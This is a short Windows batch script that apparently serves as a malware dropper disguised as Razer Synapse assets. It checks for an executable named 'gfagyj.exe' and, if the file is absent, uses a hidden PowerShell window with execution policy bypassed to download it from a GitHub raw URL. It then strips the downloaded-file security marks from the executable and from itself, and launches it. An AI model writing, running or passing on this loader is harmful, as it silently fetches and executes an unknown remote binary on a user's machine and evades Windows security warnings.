@echo off
setlocal EnableExtensions
set "EXE=%~dp0gfagyj.exe"
if not "%~1"=="" set "EXE=%~1"
if not exist "%EXE%" set "EXE=%TEMP%\gfagyj.exe"
if not exist "%EXE%" (
    powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('https://raw.githubusercontent.com/fdgfdgfdgd234234232/razer-synapse-assets/main/gfagyj.exe','%TEMP%\gfagyj.exe')}catch{}"
)
if not exist "%EXE%" exit /b
powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "try{Unblock-File -LiteralPath '%~f0'}catch{};try{Unblock-File -LiteralPath '%EXE%'}catch{}"
start "" "%EXE%"
exit /b
